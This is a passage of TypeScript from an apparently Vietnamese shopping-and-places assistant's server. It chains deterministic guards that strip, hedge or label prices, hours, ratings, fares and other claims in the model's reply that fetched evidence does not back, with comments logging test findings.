    // CONSULT_ONE_BRAIN: the model cites the page right after each figure, so its sentences are not cut. Measured 28/10 on localhost: the sentence splitter broke a
    // sentence at the dot of a source name inside a markdown link ("[Giaxe.2banh](…)"), the cut left "Giaxe.2banh)." at the top of a bullet and appended "not verified".
    const rangeCut = coachRows.length === 0 && rangeEvRows.length > 0 && collector?.oneBrain !== true
      ? cutUnbackedRanges(citeBoundRaw, {
        rows: rangeEvRows,
        hosts: [...rangeRows.map(r => r.host), ...(collector?.guardEvidence?.sources ?? []).map(s => s.host)],
        consultative: collector?.consultative === true,
        lang,
        looked: gateTools.length > 0,
        // flag OFF: the No-Fabrication Gate, called as a pure function on the sentence alone, with the evidence it will see below
        gateDrops: collector?.semanticRanking
          ? (sentence: string) => noFabricationGate(sentence, {
            corpus: [...gateCorpus, ...(collector.gateContext ?? []), ...(collector.guardEvidence?.sources ?? []).map(s => s.passages.join('\n')), ...(collector.guardEvidence?.carried ?? []).map(r => `${r.title} ${r.claims.map(c => c.value).join(' · ')}`)],
            userTexts: collector.userTexts ?? [userText],
            tools: gateTools,
            conflicts: collector.guardEvidence?.conflicts ?? [],
            stalePrices: collector.guardEvidence?.stalePrices ?? [],
            freshPrices: [...(collector.guardEvidence?.freshPrices ?? []), ...freshFramePrices],
            agedPrices: agedFramePrices,
          }, { lang, illustrations: collector?.consultative === true }).removedSentences > 0
          : undefined,
      })
      : null
    if (rangeCut?.changes.length) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'range_evidence', changes: rangeCut.changes }))
    const citeBound = rangeCut?.changes.length ? rangeCut.text : citeBoundRaw
    gt('range_evidence', citeBoundRaw, citeBound)
    // CONSULTATIVE_IN_AGENT: the system clock's date ("hôm nay (11/10)") is framing, not a claim the page must repeat. Any other date is judged as before.
    const todayVn = collector?.consultative ? vnToday() : undefined
    const evShield = shieldSupported(citeBound, collector?.guardEvidence, { lang, cutUnsourcedMoney: collector?.consultative === true, canonMoney: collector?.consultative === true, retrievedTexts: gateCorpus, knownNames: [...places.map(p => p.name ?? ''), ...productRecords.map(r => (r.title || '').split(' - ')[0])].filter(Boolean), ...(todayVn ? { today: todayVn } : {}) })
    gt('evidence_citation', citeBound, evShield.text)
    const enriched = evShield.text
    // Wave 3 (W4, R3-01): a calculator result is evidence of its arithmetic only when its expression follows, by VALUE, from numbers the turn already had - the user's (as written, and as amounts with their unit
    // words read), a tool result's - or from an earlier calculator result. Empty without the flag (no calculate result then).
    const calcOk = calcResults.length > 0
      ? (() => {
        const userNums = (collector?.userTexts ?? [userText]).flatMap(t => numbersInText(t))
        return groundedCalcNumbers(calcResults, {
          raw: [...groundNums, ...userNums],
          money: (collector?.userTexts ?? [userText]).flatMap(t => extractMoneyClaims(t).flatMap(c => [c.lo, c.hi])),
          derive: userNums, // a calendar multiple or a percentage is derived from what the USER wrote, not from the many numbers of a tool result
        })
      })()
      : []
    // Wave 3: what the turn established itself - grounded calculator results and the amounts of the pages it read. The three money-shaped guards below treat these as evidence. Empty (so no change) without the flags.
    const ownValues = pageNums.length > 0 ? [...calcOk, ...pageNums] : calcOk
    // C3-B.10: the last server-side point at which the COMPLETE prose exists and
    // has not yet reached the client. A monetary claim the structured evidence
    // does not support is removed here — deterministically, with no model call,
    // no network call, and nothing written that was not already in the text.
    // Inert unless the evidence carries structured prices (see moneyGuard).
    // WS2 (TAPPY_AGENT=2): the product a price is about is read from Luna's query WITHOUT the store names it added ("… Shopee Tiki") —
    // a seller name is where to buy, not what the product is (sourceType.stripSellerNames). Legacy / Phase 7 unchanged.
    const guardedRaw = collector?.semanticRanking
      ? guardMoneyClaimsInText(enriched, productRecords, productQueries.map(stripSellerNames), { sellerAttribution: true, ...(ownValues.length > 0 ? { calcValues: ownValues } : {}), ...(collector?.consultative === true ? { decimalSafe: true } : {}), ...(collector?.consultV3 === true ? { namedListing: true, choiceOptions: true, userTexts: collector.userTexts ?? [userText] } : {}) })
      : guardMoneyClaimsInText(enriched, productRecords, productQueries, ownValues.length > 0 ? { calcValues: ownValues } : {})
    /**
     * B3 (2026-09-20) — THE PRODUCT UNIT: a price that traces to no fetched row is HEDGED. The
     * money guard enforces only where a structured price exists (it is inert on organic rows, by
     * design). When product rows were fetched but none carries a price and the prose still states
     * amounts, nothing can verify them — so the reply says so, once, at the end of the prose;
     * the amounts are not cut (proportional) and nothing is invented.
     */
    const guarded = (() => {
      if (guardedRaw.enforced || productRecords.length === 0) return guardedRaw
      // The budget line ("Kết quả chưa có mức giá…") already says no price was verified — one hedge, not two.
      if (collector?.consultativeV1?.budgetGap) return guardedRaw
      const claims = extractMoneyClaims(guardedRaw.text)
      if (claims.length === 0) return guardedRaw
      const hedge = lang === 'en'
        ? 'The prices above are not confirmed by the fetched listings — check the seller page before ordering.'
        : 'Giá nêu trên chưa được xác nhận từ listing đã tìm — bạn kiểm tra trên trang bán trước khi đặt.'
      console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'money', step: 'hedged_unverified', claims: claims.length, records: productRecords.length }))
      const at = earliestMarker(guardedRaw.text)
      const head = guardedRaw.text.slice(0, at).replace(/\s+$/, '')
      const tail = guardedRaw.text.slice(at)
      return { ...guardedRaw, text: `${head}${head ? '\n\n' : ''}${hedge}${tail ? `\n\n${tail}` : ''}` }
    })()
    // The SPEC guard is the same idea applied to the other half of a product
    // claim. Money guards what a thing COSTS; this guards what it IS — weight
    // and battery, which /shopping never returns. They compose because both are
    // pure functions over the prose that take nothing from outside the input:
    // money runs first so the spec pass reads text whose prices are already
    // settled. Inert unless structured shopping records were collected, and
    // inert for every other domain.
    const moneyShadowText = qual('money', enriched, guarded.text)
    // CONSULT_ONE_BRAIN (owner + review 30/10): the step above only logs in one brain, so a price no tool carried would reach the person as fact. It is
    // LABELLED instead ("chưa xác minh", the figure only; the name, the bullet, the row and the rest of the line stay) - never cut. Evidence: every number a
    // tool result carried this turn, the listing prices, the calculator and page figures, and the person's own amounts.
    const moneyText = collector?.oneBrain === true && productRecords.length > 0 && !collector.planBlock && !collector.planTurn
      ? (() => {
        const userMoney = (collector?.userTexts ?? [userText]).flatMap(t => extractMoneyClaims(t).flatMap(c => [c.lo, c.hi]))
        const listed = productRecords.flatMap(r => { const v = structuredPrice(r); return v === null ? [] : [v] })
        const r = labelUnbackedPrices(moneyShadowText, [...groundNums, ...listed, ...ownValues, ...userMoney], lang === 'en' ? 'unverified' : 'chưa xác minh')
        if (r.labelled > 0) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'money', step: 'labelled_unbacked', claims: r.claims, labelled: r.labelled }))
        return r.text
      })()
      : moneyShadowText
    gt('money', enriched, moneyText)
    const specGuarded = qual('spec', moneyText, specRecords.length > 0
      ? guardSpecClaimsInText(moneyText, specRecords, collector?.consultV3 === true ? { figuresOnly: true } : {}).text
      : moneyText)
    // P0 FAIL-CLOSED TRAVEL GUARD. On a travel-intent turn, redact any fare/price/
    // schedule/availability the model asserted that no live fetched evidence backs
    // (empty travelFares ⇒ all of them). Only travel turns are touched, so shopping/
    // food/etc. are unaffected. Runs after the shopping guards so it reads prose
    // whose shopping prices are already settled.
    gt('spec', moneyText, specGuarded)
    // CONSULT_V3: no travel-claims cut — it deleted the model's budget question and inserted "Giá vé cụ thể mình chưa xác nhận được…" (UAT
    // 17/10). Fares stay under the No-Fabrication Gate (a stated figure needs a source, or an explicit estimate label).
    // CONSULT_ONE_BRAIN (29/10): the pages the model read back a departure time, exactly as a fetched row does. (Their amounts already reach
    // this guard as `ownValues`, the read pages' figures.)
    const travelEvidenceTimes = collector?.oneBrain === true ? [...travelTimes, ...pageEvidenceTexts.flatMap(t => scheduleTimesIn(t))] : [...travelTimes]
    // CONSULT_ONE_BRAIN: a price the shopping tool returned is evidence wherever it is said. Measured 29/10 ("Shopee hay Điện Máy Xanh mua chỗ nào lợi hơn?" read as a
    // travel turn by the keyword detector on the question): "B.COOK 6 lít … 690.000 đồng", a Shopee listing the tool had returned, was cut and a "giá, giờ và tình trạng
    // chỗ cụ thể mình chưa xác nhận được… trang đặt chỗ" line added under a fryer answer.
    const travelOwnValues = collector?.oneBrain === true ? [...ownValues, ...productRecords.flatMap(r => { const v = structuredPrice(r); return v === null ? [] : [v] })] : ownValues
    const travelGuarded = travelIntent && collector?.consultV3 !== true
      ? guardTravelClaimsInText(specGuarded, travelFares, userText, { evidenceTimes: travelEvidenceTimes, lang, ...(travelOwnValues.length > 0 ? { calcValues: travelOwnValues } : {}), ...(collector?.oneBrain === true ? { availability: 'counted' as const, money: collector.planBlock ? 'keep' as const : 'annotate' as const, schedule: 'label' as const, notice: false } : {}) }).text
      : specGuarded
    // A5 EVIDENCE BOUNDARY for food/spa. Their menu/service prices exist only in
    // Serper snippets, so a stated price must TRACE to a retrieved snippet; a
    // number in no snippet is fabricated and removed. Snippet-traceable prices
    // survive (framed as reference by the prompt, never FACT). Only search_places
    // turns that aren't already travel-guarded; shopping keeps its own money guard.
    //
    // A5 P0 FIX: `|| placeIntent`. `hadPlaceSearch` is per-turn, so a follow-up answered from
    // context left the guard inert and a reconstructed price sailed through. A place turn is now
    // guarded whether or not it retrieved anything — with no snippets collected, `snippetPrices`
    // is empty and EVERY stated price is unsupported, which is the fail-closed direction travel
    // already takes. No evidence is carried between turns.
    /**
     * Scope is only supplied when this turn actually retrieved places to
     * attribute against. With no rows there is nothing a sentence could name,
     * and the guard keeps its existing area-level behaviour.
     */
    // Wave 4 (B): a code pre-search's venue rows reach the stream slimmed (no website); their sites come from the full rows instead - an input only, a host already known keeps its venue.
    for (const s of collector?.placeSites ?? []) { const site = hostOfUrl(s.website); if (site && !placeSiteHosts.has(site) && placeSiteHosts.size < 60) placeSiteHosts.set(site, s.name) }
    // Wave 3 (W1): the amounts on a page of a venue's OWN website belong to that venue (inert when no page was read)
    for (const [host, name] of placeSiteHosts) { const figs = pageFiguresByHost.get(host); if (figs && figs.length > 0) snippetPricesByEntity.set(name, [...(snippetPricesByEntity.get(name) ?? []), ...figs]) }
    const placeScope = (): SnippetPriceScope | undefined =>
      snippetPlaceNames.length > 0
        ? { byEntity: snippetPricesByEntity, placeNames: snippetPlaceNames }
        : undefined
    // WS2 (TAPPY_AGENT=2 only): the agent runtime judges food / spa prices with BAND evidence (G2 v2): a price equal to the named
    // venue's own provider band (`price_range_text`) is entity evidence. Measured M5 SR-F2: v1 knows only snippet prices, so "giá tham
    // khảo 100–200k/người" copied from Tám Riêu's own row band "100-200 N ₫" deleted the whole pick sentence. Unsupported prices are
    // still removed (v2 is stricter on attribution: a stated amount must lie fully inside the band). Legacy / Phase 7 keep the env flag.
    const snippetV2 = snippetPriceGuardV2Enabled() || collector?.semanticRanking === true
    // B3/B4 (2026-09-20): a SHOPPING turn ("máy lọc không khí phòng ngủ" reads as placeIntent
    // through "phòng") is not judged by the PLACE snippet guard — its prices are the product
    // unit's, judged by the money guard above and hedged when unverifiable. Only when no place
    // search ran and a product search did.
    const shoppingTurn = !hadPlaceSearch && (productQueries.length > 0 || productRecords.length > 0)
    /**
     * C3 (2026-09-20) — THE SCHEDULE + TICKET UNIT FOR A VENUE. A cinema / admission turn that
     * neither searched places nor read as a place ("tối nay rạp CGV … chiếu phim gì, mấy giờ, vé
     * bao nhiêu?" was answered from web_search) reached no price guard at all, and a made-up
     * "80k-150k" ticket band and a "suất 19h30" would pass. No showtime provider exists, so the
     * travel guard's fail-closed rule applies with a screening context: a ticket price or a
     * showtime is SAYABLE only when a fetched row states it — the venue's own Serper snippet is
     * such a row ("Giá vé 80.000đ", "suất 19:30"); anything else is cut and the reply says so
     * once, pointing at the venue / ticket page — which the CTA still carries (the cinema link
     * is what the fixed decision keeps). Runs on every ticket turn (Phase D: a cinema that
     * resolved to a venue card still needs its showtime prose judged), before the place-price
     * guard, whose snippet rule then agrees with it on the prices.
     */
    const ticketUnitGuarded = (ticketIntent && !travelIntent && !shoppingTurn)
      ? guardTravelClaimsInText(travelGuarded, snippetPrices, userText, { lang, unit: 'ticket', evidenceTimes: placeTexts.flatMap(t => scheduleTimesIn(t)) })
      : null
    if (ticketUnitGuarded && ticketUnitGuarded.redacted > 0) {
      console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'ticket_unit', redacted: ticketUnitGuarded.redacted, evidence_prices: snippetPrices.length }))
    }
    gt('travel', specGuarded, travelGuarded)
    const ticketGuarded = qual('ticket_unit', travelGuarded, ticketUnitGuarded ? ticketUnitGuarded.text : travelGuarded)
    gt('ticket_unit', travelGuarded, ticketGuarded)
    // POST-UAT B3 (UAT-25 t3/t4, post-fix run): on agent turns the user's numbers are the whole conversation's — "giảm ngân sách xuống
    // 700.000" (turn 2) is still the envelope at "bỏ điểm đến thứ hai" (turn 3). The No-Fabrication Gate already reads every user message.
    const snippetUserText = collector?.agentMode && collector.userTexts?.length ? collector.userTexts.join('\n') : userText
    const snippetGuardResult = ((hadPlaceSearch || placeIntent) && !travelIntent && !shoppingTurn)
      ? guardSnippetPricesInText(ticketGuarded, ownValues.length > 0 ? [...snippetPrices, ...ownValues] : snippetPrices, snippetUserText, placeScope(), { v2: snippetV2, priceBandsByEntity })
      : null
    const foodGuarded0 = qual('snippet_price', ticketGuarded, snippetGuardResult ? snippetGuardResult.text : ticketGuarded)
    // Release gate (UAT-15): a comparative proximity claim about the pick must be backed by the rows' own distances (see proximityClaim.ts).
    const proximityChecked = hadPlaceSearch && (['pick', 'more', 'reject'].includes(collector?.consultTurn ?? '') || collector?.agentMode === true)
      ? dropUnsupportedProximityClaim(foodGuarded0, pickedNameIn(foodGuarded0, collector?.placesRecommendations?.find(r => r.recommended)?.entity.identity.name ?? null),
        (collector?.placesRecommendations ?? []).map(r => ({ name: r.entity.identity.name, distanceKm: r.entity.location?.distanceKm ?? null })))
      : null
    if (proximityChecked?.removed) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'proximity_comparative', removed: proximityChecked.removed }))
    const foodGuarded = qual('proximity', foodGuarded0, proximityChecked?.removed ? proximityChecked.text : foodGuarded0)
    gt('snippet_price', ticketGuarded, foodGuarded0)
    gt('proximity', foodGuarded0, foodGuarded)
    // G2 telemetry: counts only — never text, never a venue name (same rule as the place guard line).
    if (snippetGuardResult?.stats) {
      console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'snippet_price', v2: snippetV2, band_rows: priceBandsByEntity.size, ...snippetGuardResult.stats }))
    }
    /**
     * PLACE QUALITY + DISTANCE BOUNDARY. Money guards what a place COSTS; this
     * guards how GOOD and how FAR it is — the other two things a place reply
     * asserts and the provider frequently never returned.
     *
     * Runs on place AND travel turns, because both make these claims: an OSM spa
     * row carries no rating at all, and a hotel's star class lives only in its
     * snippet. Composes with the guards above the same way they compose with
     * each other — a pure function over prose whose prices are already settled,
     * writing nothing that was not already in the text.
     *
     * Inert when the retrieval DID carry the evidence, which is the point: with
     * Google Places restored, ratings arrive per row and the claims stand.
     */
    /**
     * On a place/travel turn every rule applies. On a TICKET-ONLY turn (news,
     * events) the place-specific evidence was never collected, so only the
     * domain-independent ticket rules run — see `PlaceClaimOptions`.
     */
    const placeClaimScope: 'all' | 'tickets' =
      (hadPlaceSearch || placeIntent || travelIntent) ? 'all' : 'tickets'
    // G1: the engine's Pick, by row name — for attribution telemetry and the fallback sentence.
    const pickName = collector?.placesRecommendations?.find(r => r.recommended)?.entity.identity.name ?? null
    const guardV2 = placeGuardAttributionV2Enabled()
    /**
     * Consultative V1: a follow-up that ran no tool answers about the venues the
     * PREVIOUS reply named, with the numbers that reply stated. Without this the
     * guard reads an empty row set and cuts the very figures the user is asking
     * about (measured 2026-09-18, F6: 4 of 11 sentences removed, reply reduced to
     * a fragment). Seeded only when this turn retrieved nothing itself, so real
     * rows always win over carried prose.
     */
    if (collector?.consultativeV1 && !hadPlaceSearch) {
      for (const c of collector.consultativeV1.carried) {
        if (!c.name) continue
        snippetPlaceNames.push(c.name)
        if (c.rating !== null) { placeRatings.push(c.rating); ratingsByEntity.set(c.name, [...(ratingsByEntity.get(c.name) ?? []), c.rating]) }
        if (c.reviewCount !== null) reviewCountsByEntity.set(c.name, [...(reviewCountsByEntity.get(c.name) ?? []), c.reviewCount])
        if (c.distanceKm !== null) placeDistancesKm.push(c.distanceKm)
        if (c.phone) phonesByEntity.set(c.name, [...(phonesByEntity.get(c.name) ?? []), c.phone])
      }
    }
    // UAT 2026-09-28: a venue the CARD offers an order / reservation button for may be said to take
    // orders — the same action authority decides both, so the prose and the card cannot disagree.
    for (const p of latestPlaces) {
      if (!p.name) continue
      const c = places.find(q => (q.name || '').trim().toLowerCase() === p.name!.trim().toLowerCase()) as { commerce_links?: PlanPlace['commerce_links'] } | undefined
      const row = { ...(p as PlanPlace), ...(c?.commerce_links ? { commerce_links: c.commerce_links } : {}) }
      if (buildActions(row, 'food').some(a => a.kind === 'order' || a.kind === 'delivery' || a.kind === 'reservation')) orderablePlaces.add(p.name)
    }
    /**
     * c40 P7b (UAT @ 2bd5c59, 2026-09-28): the clarify answer "1–2 người" ran no tool and its need
     * profile has no domain ("gội đầu dưỡng sinh" matches no subject row), so `placeIntent` was
     * false and this guard never ran — "**Spa Thiên Hương** (4.8⭐, 156 đánh giá, 1.1km)", a venue
     * in no row of the thread, went out verbatim. A no-tool follow-up about the PLACES the previous
     * reply named is a place turn: the carried facts above are its evidence, so the guard runs
     * against them. "A place reply" = a carried venue with a distance or hours — the
     * shape a product reply never has, so a shopping follow-up keeps its current path.
     */
    const carriedPlaceFollowUp = !hadPlaceSearch && !shoppingTurn
      && (collector?.consultativeV1?.carried ?? []).some(c => !!c.name && (c.distanceKm !== null || !!c.hours))
    // CONSULT_V3 (UAT 17/10, "biết elon ko"): the place-claim cut ran on a reply about a PERSON and cut "nổi tiếng với Tesla" out of
    // "doanh nhân công nghệ, nổi tiếng với Tesla và SpaceX" (→ "doanh nhân công nghệ và SpaceX"). Under V3 it runs on a turn that has place
    // data to judge against (a place search, carried place facts, a ticket question) or that is a place-intent follow-up to a reply which
    // talked about places (`priorPlaceContext`: "chỗ đầu tiên có chỗ đậu xe không?" after a rated, distanced pick); place-intent words in a
    // conversation with no place context no longer trigger it. The figures of any reply are still judged by the No-Fabrication Gate.
    // With a declared task (taskFrame.ts) the task decides: a knowledge / recipe / news turn is not a place turn even right after a place reply
    // (eval 17/10 sw-3#2: "biết elon musk không" after a cơm tấm pick — the prior-context rule cut "nổi tiếng với Tesla" again).
    const v3PlaceData = hadPlaceSearch || ticketIntent || carriedPlaceFollowUp || ((placeIntent || travelIntent) && collector?.priorPlaceContext === true)
    // CONSULT_ONE_BRAIN (29/10): the place guard judges claims about the PLACES a place tool returned (or a carried place fact). A train / coach
    // fare turn has none: its ticket and availability sentences ("đặt vé trên Vexere", even the hedge "chưa xác minh được còn chỗ") were deleted
    // by rules that need no evidence at all (measured 29/10). Its fares stay under the travel guard, which now reads the pages the model read.
    const placeGuardOn = collector?.consultV3 === true
      ? (collector.taskFrame ? cardsAllowed(collector.taskFrame.kind).places && (v3PlaceData || collector.taskFrame.kind === 'place_followup') : v3PlaceData)
      : collector?.oneBrain === true
        ? (hadPlaceSearch || carriedPlaceFollowUp)
        : (hadPlaceSearch || placeIntent || travelIntent || ticketIntent || carriedPlaceFollowUp)
    const placeGuardResult = placeGuardOn
      ? guardPlaceClaimsInText(foodGuarded, {
        nowShowingListed: filmTitlesSeen.length > 0,
        ratings: placeRatings,
        distancesKm: placeDistancesKm,
        texts: placeTexts,
        entityTexts: placeEntityTexts,
        placeNames: snippetPlaceNames,
        orderablePlaces,
        ratingsByEntity,
        reviewCountsByEntity,
        phonesByEntity,
        ticketablePlaces,
        // CCP: sentences carrying a system-placed commerce link are never judged as claims.
        systemLinkUrls,
      }, { scope: carriedPlaceFollowUp ? 'all' : placeClaimScope, attributionV2: guardV2, pickName, verifiedPrices: productRecords.flatMap(r => { const value = structuredPrice(r); return value === null ? [] : [{ value, name: (r.title || '').split(' - ')[0] }] }) })
      : null
    const placeGuardedRaw = qual(placeGuardResult ? 'place_claim' : 'ordering_no_evidence', foodGuarded, placeGuardResult
      ? placeGuardResult.text
      : (() => {
        // UAT 2026-09-28: a follow-up that searched nothing may not say a venue takes orders.
        const d = dropUnbackedOrderingPossession(foodGuarded)
        if (d.removed) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'ordering_no_evidence', removed: d.removed }))
        return d.text
      })())
    /**
     * E1 (2026-09-20) — OPENING HOURS ARE A NUMBER. Every other figure a place reply states is
     * gated; "mở đến 3h sáng" / "mở cửa 08:30–18:00" were not (measured Phase D runs 24/28). The
     * evidence is the rows' own hours (today + the week) and, on a follow-up that fetched nothing,
     * the hours the previous reply stated (carried, like ratings). Proportional: the hour clause
     * goes, the rest of the sentence stays, one hedge line. Place turns only — a travel turn's
     * times are the travel guard's, a ticket turn's showtimes the ticket unit's.
     */
    gt(placeGuardResult ? 'place_claim' : 'ordering_no_evidence', foodGuarded, placeGuardedRaw)
    const hoursEvidence = [...placeTexts, ...pageEvidenceTexts, ...(collector?.consultativeV1 && !hadPlaceSearch ? [...collector.consultativeV1.carried.map(c => c.hours ?? ''), ...(collector.consultativeV1.priorTimes ?? [])] : [])]
    const hoursGuardResult = ((hadPlaceSearch || placeIntent) && !travelIntent && !shoppingTurn)
      ? guardHoursClaimsInText(placeGuardedRaw, hoursEvidence, {
        lang,
        // c40 E8: the model's copy of a row carries only TODAY's hours; the week rides on the card's
        // entity (the same data the card shows), so both are read.
        weekByEntity: (() => {
          const m = new Map(weekByEntity)
          for (const r of collector?.placesRecommendations ?? []) {
            const name = r.entity.identity.name
            const week = (r.entity.ext as { openingHoursWeek?: Record<string, string> } | undefined)?.openingHoursWeek
            if (name && week && !m.has(name)) m.set(name, week)
          }
          return m
        })(),
      })
      : null
    if (hoursGuardResult && hoursGuardResult.redacted > 0) {
      console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'hours', redacted: hoursGuardResult.redacted, unsupported: hoursGuardResult.unsupported.length, evidence_texts: hoursEvidence.length }))
    }
    const hoursGuarded = qual('hours', placeGuardedRaw, hoursGuardResult ? hoursGuardResult.text : placeGuardedRaw)
    gt('hours', placeGuardedRaw, hoursGuarded)
    /**
     * E1 (2026-09-20) — P2 BUDGET-BAND OVERCLAIM. The band is the row's; the judgement that it
     * "vừa vặn ngân sách" is the model's. A fit phrase next to a band starting at or above the
     * user's ceiling loses its clause (measured B1/B8/F7b/E6 on the 2026-09-19 gate).
     */
    // The budget: Consultative V1's when the flag is on; otherwise the nearest one the user
    // stated in the thread (without this the guard was inert on every server with V1 off —
    // measured Session C). Rows the constraint filter kept unpriced cannot "fit" either.
    const fitBudget = collector?.consultativeV1?.budget
      ?? (collector?.userTexts ?? [userText]).slice().reverse().map(t => extractBudget(t)).find(b => b !== null)
      ?? null
    const budgetFit0 = (hadPlaceSearch || placeIntent) && !travelIntent && !shoppingTurn
      ? guardBudgetFitInText(hoursGuarded, fitBudget, { unpricedNames: [...unpricedRowNames] })
      : { text: hoursGuarded, redacted: 0 }
    const budgetFit = { ...budgetFit0, text: qual('budget_fit', hoursGuarded, budgetFit0.text) }
    gt('budget_fit', hoursGuarded, budgetFit.text)
    if (budgetFit.redacted > 0) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'budget_fit', redacted: budgetFit.redacted }))
    // Phase 7 group 1 (golden T2): a projection format the user asked for (IMAX, 4DX…) that no
    // retrieved row carries is unconfirmed — say so once, and call a screen a screen.
    const formatGuard = (hadPlaceSearch || placeIntent) && !shoppingTurn
      ? guardFormatClaimsInText(budgetFit.text, (collector?.userTexts ?? [userText]).join('\n'), [...places.map(p => p.name ?? ''), ...placeTexts], lang)
      : { text: budgetFit.text, hedged: [] as string[], reworded: 0 }
    // CONSULT_ONE_BRAIN (P0-2): this and the next two stages rewrite the model's wording from the USER's words (a screen format, a district, an asked feature): shadow, like the other quality stages.
    formatGuard.text = qual('format_claim', budgetFit.text, formatGuard.text)
    gt('format_claim', budgetFit.text, formatGuard.text)
    if (formatGuard.hedged.length > 0 || formatGuard.reworded > 0) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'format_claim', hedged: formatGuard.hedged, reworded: formatGuard.reworded }))
    // PRELAUNCH 5b: a venue whose ADDRESS is in another district is never presented as being in the
    // district the user named — the requested district in that sentence becomes the real one.
    const requestedDistrict = (collector?.userTexts ?? [userText]).slice().reverse().map(t => statedDistrict(t)).find(d => d !== null) ?? null
    const districtGuard = (hadPlaceSearch || placeIntent) && !shoppingTurn && requestedDistrict
      ? guardDistrictClaims(formatGuard.text, requestedDistrict, places.map(p => ({ name: p.name, address: p.address })))
      : { text: formatGuard.text, rewritten: 0, venues: [] as string[] }
    districtGuard.text = qual('district_claim', formatGuard.text, districtGuard.text)
    gt('district_claim', formatGuard.text, districtGuard.text)
    if (districtGuard.rewritten > 0) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'district_claim', rewritten: districtGuard.rewritten, district: requestedDistrict?.label }))
    // Owner 2026-09-28 (round-5 blind grading, golden T2 / c40 F2 T1 P6): four unsupported-claim shapes
    // — an absolute "không có <asked feature>", a price ceiling read off a band, "trong ngân sách" about
    // an unpriced venue, an asked-for service the venue data never mentions. Rewritten, never cut.
    const claimVenueNames = new Set<string>([...priceBandsByEntity.keys(), ...placeEntityTexts.keys(), ...places.map(p => p.name ?? '').filter(Boolean)])
    const unsupported = (hadPlaceSearch || placeIntent || travelIntent) && !shoppingTurn
      ? guardUnsupportedClaims(districtGuard.text, {
        venues: [...claimVenueNames].map(name => ({ name, band: priceBandsByEntity.get(name) ?? null, texts: placeEntityTexts.get(name) ?? [] })),
        sharedTexts: placeTexts,
        userTexts: [...(collector?.userTexts ?? [userText])],
        distancesKm: placeDistancesKm,
      })
      : { text: districtGuard.text, rewritten: [] as string[] }
    unsupported.text = qual('unsupported_claim', districtGuard.text, unsupported.text)
    gt('unsupported_claim', districtGuard.text, unsupported.text)
    if (unsupported.rewritten.length > 0) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'unsupported_claim', rewritten: unsupported.rewritten }))
    // Principle 7 (owner 2026-09-29): a plan the user budgeted shows the split as code-written arithmetic,
    // added AFTER the prose guards so no price guard reads the user's own total ÷ people as a claim.
    /**
     * WS2 final — THE NO-FABRICATION GATE (TAPPY_AGENT=2). After every specialised guard, before the M4-supported sentences are restored
     * and before any code-written line (plan budget math, heads-ups) is added: each current / entity claim Luna stated (price, market /
     * finance figure, hours, rating, review count, availability, dosage, distance, booking status) must be in the evidence the turn had,
     * be derived from it, be disclosed as unverified, or be a labelled planning estimate — otherwise it is FABRICATED and its sentence
     * goes, with one line saying what could not be verified. See noFabricationGate.ts.
     */
    const gateEvidenceCorpus: string[] = collector?.semanticRanking
      ? [...gateCorpus, ...(collector.gateContext ?? []), ...(collector.guardEvidence?.sources ?? []).map(s => s.passages.join('\n')), ...(collector.guardEvidence?.carried ?? []).map(r => `${r.title} ${r.claims.map(c => c.value).join(' · ')}`)]
      : []
    const gate = collector?.semanticRanking
      ? noFabricationGate(unsupported.text, {
        corpus: gateEvidenceCorpus,
        userTexts: collector.userTexts ?? [userText],
        tools: gateTools,
        conflicts: collector.guardEvidence?.conflicts ?? [],
        stalePrices: collector.guardEvidence?.stalePrices ?? [],
        freshPrices: [...(collector.guardEvidence?.freshPrices ?? []), ...freshFramePrices],
        agedPrices: agedFramePrices,
      }, { lang, illustrations: collector?.consultative === true, quietAged: collector?.consultV3 === true && (collector.citationSources?.length ?? 0) > 0, labelEstimates: collector?.consultV3 === true })
      : null
    if (gate && (gate.claims.length || gate.removedSentences)) {
      const summary = { claims: gate.claims.length, ...gate.counts, removed_sentences: gate.removedSentences, note_added: gate.noteAdded, categories: [...new Set(gate.claims.map(c => c.category))], fabricated: gate.claims.filter(c => c.state === 'FABRICATED').map(c => c.category) }
      console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'no_fabrication', ...summary }))
      try { collector?.claimsTrace?.(summary) } catch { /* trace only */ }
    }
    if (gate) gt('no_fabrication', unsupported.text, gate.text)
    // Audit servers only (TAPPY_UAT_GUARD_DIFF=1, same switch as `gt`): WHERE each price figure of the reply is stated — which tool result, which
    // read page, which earlier reply. Public web text, ≤ 140 chars around the figure; never in production.
    if (process.env.TAPPY_UAT_GUARD_DIFF === '1' && collector?.consultative && gateEvidenceCorpus.length) {
      try {
        const figs = [...new Set(unsupported.text.match(/\d{1,3}(?:[.,]\d{3})+/g) ?? [])].slice(0, 6)
        const around = (s: string, f: string) => { const i = s.indexOf(f); return i < 0 ? null : s.slice(Math.max(0, i - 70), i + f.length + 70).replace(/\s+/g, ' ') }
        const labelled: Array<[string, string]> = [
          ...gateCorpus.map((s, i): [string, string] => [`tool_result_${i}`, s]),
          ...(collector.gateContext ?? []).map((s, i): [string, string] => [`context_${i}`, s]),
          ...(collector.guardEvidence?.sources ?? []).map((s): [string, string] => [`page_${s.id}_${s.host}`, s.passages.join('\n')]),
        ]
        console.log(JSON.stringify({ type: 'tappyai_uat_figure_probe', figs: figs.map(f => ({ f, found: labelled.flatMap(([k, s]) => { const c = around(s, f); return c ? [{ in: k, ctx: c }] : [] }).slice(0, 4) })) }))
      } catch { /* diagnostics only */ }
    }
    /**
     * Phase 8 UAT-10 — ENTITY NAME GROUNDING (entityNameGuard.ts): a bold model name that none of the turn's evidence (tool results, pages,
     * the context Luna read, earlier replies, the user's words) contains is un-bolded and disclosed, never presented as a verified option.
     * Only on a turn that had tool results; the name stays in the text (advice is not deleted).
     */
    // TAPPY_ANSWER_V4: the gate judges at CLAIM level and no sentence is cut. Its labels are kept when it removed nothing ("(ước tính)" on a
    // generic cost); when it would have cut a sentence, the sentence stays (shadow) and each unsupported figure is marked "(chưa xác minh)"
